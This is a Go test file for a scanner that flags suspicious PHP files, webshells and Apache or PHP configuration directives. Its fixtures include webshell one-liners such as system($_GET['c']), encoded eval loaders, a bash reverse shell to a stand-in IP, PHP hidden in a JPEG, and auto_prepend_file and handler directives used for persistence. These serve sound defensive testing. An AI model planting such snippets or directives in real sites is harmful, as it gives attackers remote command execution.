package suspect_test

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"golang.org/x/sys/unix"

	"github.com/inode64/fsledger/internal/suspect"
)

const plainScript = "a/page.php"

// inspected writes content below a temporary directory and lists the rules that match, with their level.
func inspected(t *testing.T, name, content string) string {
	t.Helper()

	path := filepath.Join(t.TempDir(), name)

	err := os.MkdirAll(filepath.Dir(path), 0o700)
	if err != nil {
		t.Fatal(err)
	}

	err = os.WriteFile(path, []byte(content), 0o600)
	if err != nil {
		t.Fatal(err)
	}

	findings := suspect.File(path)
	rules := make([]string, 0, len(findings))

	for _, finding := range findings {
		rules = append(rules, finding.Level+":"+finding.Rule)
	}

	return strings.Join(rules, " ")
}

func TestCodeRules(t *testing.T) {
	t.Parallel()

	const encoded = "high:encoded-code"

	for _, test := range []struct{ name, content, want string }{
		{plainScript, `<?php eval(base64_decode($code));`, encoded},
		{plainScript, `<?php eval("?>".gzinflate(base64_decode($code)));`, encoded},
		{"vendor/page.php", `<?php @EVAL ( str_rot13 ($code));`, encoded},
		{plainScript, `<?php system($_GET["c"]);`, "high:runs-request"},
		{plainScript, `<?php eval(@$_POST[1]);`, "high:runs-request"},
		{"a/page.phtml", `<?php $_COOKIE['f']($_COOKIE['a']);`, "high:calls-request"},
		{plainScript, `<?php $title = "WSO 2.5";`, "high:webshell-mark"},
		{plainScript, `<?php exec("bash -c 'bash -i >& /dev/tcp/192.0.2.1/1'");`, "high:reverse-shell"},
		{plainScript, `<?php include $_GET['page'];`, "low:includes-request"},
		{plainScript, `<?php $data = base64_decode($_POST['data']);`, "low:decodes-request"},
		{plainScript, `<?php $f = ` + strings.Repeat("chr(65).", 12) + `'';`, "low:character-chain"},
		{plainScript, `<?php $f = "` + strings.Repeat(`\x41`, 40) + `";`, "low:hex-escapes"},
		{plainScript, `<?php $a($b($c($d)));`, "low:nested-calls"},
		{plainScript, "<?php $a(\n$b(\t$c(42)));", "low:nested-calls"},
		{plainScript, `<?php eval($x); $x = "` + strings.Repeat("QUJD", 750) + `";`, "low:encoded-block"},
		{plainScript, `<?php move_uploaded_file($_FILES['f']['tmp_name'], 'x');`, "low:small-uploader"},
		{"vendor/page.php", `<?php $a($b($c($d))); include $_GET['page'];`, ""},
		{plainScript, `<?php echo htmlspecialchars($_GET['page']);`, ""},
		{"a/page.txt", `<?php system($_GET["c"]);`, ""},
	} {
		if got := inspected(t, test.name, test.content); got != test.want {
			t.Errorf("%s %.60q: got %q, want %q", test.name, test.content, got, test.want)
		}
	}
}

func TestRequestVariables(t *testing.T) {
	t.Parallel()

	const runs = "high:runs-request"

	for _, test := range []struct{ content, want string }{
		{`<?php assert($_GETTING);`, ""},
		{`<?php assert($_GETé);`, ""},
		{`<?php assert($_get['flag']);`, ""},
		{`<?php $_cookie['method']();`, ""},
		{`<?php include $_REQUEST_PATH;`, ""},
		{`<?php include $_COOKIE2;`, ""},
		{`<?php base64_decode($_POSTAL);`, ""},
		{`<?php move_uploaded_file($_FILESYSTEM, 'x');`, ""},
		{`<?php assert($_FILESYSTEM);`, ""},
		{`<?php ASSERT($_FILES['upload']);`, runs},
		{`<?php assert($_SERVER['HTTP_ACCEPT']);`, runs},
		{`<?php include $_REQUEST`, "low:includes-request"},
	} {
		if got := inspected(t, plainScript, test.content); got != test.want {
			t.Errorf("%q: got %q, want %q", test.content, got, test.want)
		}
	}
}

func TestPlaceRules(t *testing.T) {
	t.Parallel()

	const code = `<?php echo 1;`

	for _, test := range []struct{ name, content, want string }{
		{"wp-content/uploads/2026/page.php", code, "low:php-in-uploads"},
		{"wp-content/uploads/index.php", "<?php\n// Silence is golden.\n", ""},
		{"wp-content/uploads/index.php", "<?php header('Location: ../'); exit;", ""},
		{"wp-content/uploads/mail/cache/page.php", code, ""},
		{"plugins/gallery/images/page.php", code, ""},
		{"a/.page.php", code, "low:hidden-php"},
		{"a/.php-cs-fixer.php", code, ""},
		{"a/C99.php", code, "low:webshell-name"},
		{"a/x.php", code, "low:webshell-name"},
		{"plugins/seo/x.php", code, ""},
		{"src/Curve25519/H.php", code, ""},
		{"src/Upload/Quota.php", code, ""},
		{"a/photo.jpg", "\xff\xd8\xff<?php echo 1;", "high:php-in-image"},
		{"a/photo.jpg", "\xff\xd8\xff", ""},
	} {
		if got := inspected(t, test.name, test.content); got != test.want {
			t.Errorf("%s %q: got %q, want %q", test.name, test.content, got, test.want)
		}
	}
}

func TestDirectiveRules(t *testing.T) {
	t.Parallel()

	const (
		directives = "a/.htaccess"
		phpINI     = "a/php.ini"
		userINI    = "a/.user.ini"
		handler    = "high:php-handler"
		prepend    = "high:prepended-php"
	)

	for _, test := range []struct{ name, content, want string }{
		{userINI, "auto_prepend_file=/tmp/.x\n", prepend},
		{directives, "php_value auto_append_file \"/tmp/x.gif\"\n", prepend},
		{directives, "php_value \\\n auto_prepend_file x.gif\n", prepend},
		{directives, "php_value auto_prepend_file \"/tmp/.x\n", prepend},
		{directives, "php_value auto_prepend_file '/tmp/.x", prepend},
		{directives, "php_value auto_prepend_file \"none\nphp_value auto_append_file \"\n", ""},
		{userINI, "auto_prepend_file = \"/tmp/.x\n\"\n", prepend},
		{"a/.HtAccess", "php_value auto_pre\\\npend_file init.php\n", prepend},
		{phpINI, "auto_prepend_file =\nauto_append_file = none\n; auto_prepend_file = x\n", ""},
		{phpINI, "auto_prepend_file = ; no override\nauto_append_file = none; disabled\n", ""},
		{phpINI, "; example path \\\nauto_prepend_file = init.php\n", prepend},
		{userINI, "; example path \\\r\nauto_append_file = init.php\r\n", prepend},
		{userINI, "auto_pre\\\npend_file = init.php\n", ""},
		{phpINI, "auto_prepend_file_suffix = off\n", ""},
		{userINI, "auto_prepend_file = 'a;b.php'\n", prepend},
		{userINI, "auto_prepend_file = \"/path/wordfence-waf.php;extra\"\n", prepend},
		{userINI, "auto_prepend_file = '/srv/www/wordfence-waf.php'\n", ""},
		{userINI, "auto_prepend_file = \"\"/tmp/x.php\n", prepend},
		{userINI, "auto_prepend_file = \"\" \"/tmp/x.php\"\n", prepend},
		{userINI, "auto_prepend_file = \"/srv/www/wordfence-waf.php\"/../../x.php\n", prepend},
		{userINI, "auto_prepend_file = \"/srv/www/\"wordfence-waf.php ; firewall\n", ""},
		{userINI, "auto_prepend_file = \"\" ; /tmp/x.php\nauto_append_file  =\n", ""},
		{directives, "php_value auto_prepend_file off\n", prepend},
		{directives, "php_value auto_prepend_file \"none\"\nphp_value auto_append_file None\n", ""},
		{directives, "php_value auto_prepend_file \"/srv/www/wordfence-waf.php\"\n", ""},
		{directives, "php_value auto_prepend_file no\"ne\"\n", prepend},
		{directives, "php_value auto_prepend_file \u00a0\n", prepend},
		{directives, "AddType application/x-httpd-php .php .jpg\n", handler},
		{directives, "AddType\tapplication/x-httpd-php .jpg\n", handler},
		{directives, "<FilesMatch\t\"\\.php$\">\nSetHandler application/x-httpd-php\n</FilesMatch>\n", ""},
		{directives, "AddHandl\\\ner application/x-httpd-php jpg\n", handler},
		{directives, "AddHandler application/x-httpd-ea-php81___lsphp .php .php8 .phtml\n", ""},
		{directives, "SetHandler application/x-httpd-php\n", handler},
		{directives, "<FilesMatch \"\\.(php|png)$\">\nSetHandler application/x-httpd-php\n</FilesMatch>\n", handler},
		{directives, "<FilesMatch \"\\.php$\">\n SetHandler \"proxy:unix:/run/php.sock|fcgi://x\"\n</FilesMatch>\n", ""},
		{directives, "<Files x.php>\nRequire all denied\n</Files>\nForceType application/x-httpd-php\n", handler},
		{"wp-content/uploads/.htaccess", "AddType application/x-httpd-php .php\n", handler},
		{"wp-content/uploads/.htaccess", "<Files *.php>\nRequire all denied\n</Files>\n", ""},
	} {
		if got := inspected(t, test.name, test.content); got != test.want {
			t.Errorf("%s %q: got %q, want %q", test.name, test.content, got, test.want)
		}
	}
}

func TestEmptyINIWords(t *testing.T) {
	t.Parallel()

	const prepend = "high:prepended-php"

	for _, test := range []struct{ value, want string }{
		{"NONE\t; \"none\"", ""},
		{"Off ; disabled", ""},
		{"no", ""},
		{"FALSE\t", ""},
		{"null", ""},
		{`"none"`, prepend},
		{`'None' ; disabled`, prepend},
		{`"no"ne`, prepend},
		{`"off"`, prepend},
		{"off.php", prepend},
	} {
		for _, name := range []string{"a/php.ini", "a/.user.ini"} {
			if got := inspected(t, name, "auto_append_file = "+test.value+"\n"); got != test.want {
				t.Errorf("%s %q: got %q, want %q", name, test.value, got, test.want)
			}
		}
	}
}

func TestDirectiveSourceLines(t *testing.T) {
	t.Parallel()

	name := filepath.Join(t.TempDir(), ".htaccess")
	content := "Options \\\r\n -Indexes\r\nphp_value \\\n auto_append_file init.php\n" +
		"AddHandl\\\ner application/x-httpd-php jpg\n"

	err := os.WriteFile(name, []byte(content), 0o600)
	if err != nil {
		t.Fatal(err)
	}

	got := suspect.File(name)
	if len(got) != 2 || got[0].Line != 3 || got[1].Line != 5 {
		t.Fatalf("want directives on source lines 3 and 5, got %+v", got)
	}
}

// A file that cannot be judged must never look clean, and only a regular file is ever opened.
func TestFilesThatCannotBeJudged(t *testing.T) {
	t.Parallel()

	padded := "<?php " + strings.Repeat(" ", suspect.MaxBytes) + `system($_GET["c"]);`
	if got := inspected(t, plainScript, padded); got != "low:too-large" {
		t.Errorf("oversized script: %q", got)
	}

	directory := t.TempDir()
	target := filepath.Join(directory, "target")

	err := os.WriteFile(target, []byte(`<?php system($_GET["c"]);`), 0o600)
	if err != nil {
		t.Fatal(err)
	}

	link, pipe := filepath.Join(directory, "link.php"), filepath.Join(directory, "pipe.php")

	err = os.Symlink(target, link)
	if err != nil {
		t.Fatal(err)
	}

	err = unix.Mkfifo(pipe, 0o600)
	if err != nil {
		t.Fatal(err)
	}

	for _, path := range []string{link, pipe, filepath.Join(directory, "missing.php")} {
		if findings := suspect.File(path); len(findings) != 0 {
			t.Errorf("%s: %v", path, findings)
		}
	}
}

func TestFindingNamesTheLineWithoutQuotingIt(t *testing.T) {
	t.Parallel()

	path := filepath.Join(t.TempDir(), "page.php")

	err := os.WriteFile(path, []byte("<?php\n$password = 'secret';\nsystem($_GET['c']);\n"), 0o600)
	if err != nil {
		t.Fatal(err)
	}

	findings := suspect.File(path)
	if len(findings) != 1 || findings[0].String() != "sospecha alta: ejecuta lo que llega en la petición, línea 3" {
		t.Fatalf("unexpected finding: %v", findings)
	}

	later := suspect.Finding{Rule: "newer-rule", Level: suspect.LevelLow, Line: 0}
	if later.String() != "sospecha baja: newer-rule" {
		t.Fatal(later)
	}
}

func FuzzFile(f *testing.F) {
	f.Add("x.php", []byte(`<?php eval(base64_decode("eA=="));`))
	f.Add(".htaccess", []byte("AddType application/x-httpd-php .jpg \\\n"))
	f.Add(".user.ini", []byte("auto_prepend_file="))

	f.Fuzz(func(t *testing.T, name string, content []byte) {
		path := filepath.Join(t.TempDir(), filepath.Base(name))
		if os.WriteFile(path, content, 0o600) != nil {
			t.Skip()
		}

		for _, finding := range suspect.File(path) {
			if finding.Line > bytes.Count(content, []byte("\n"))+1 || finding.String() == "" {
				t.Fatalf("invalid finding %+v", finding)
			}
		}
	})
}
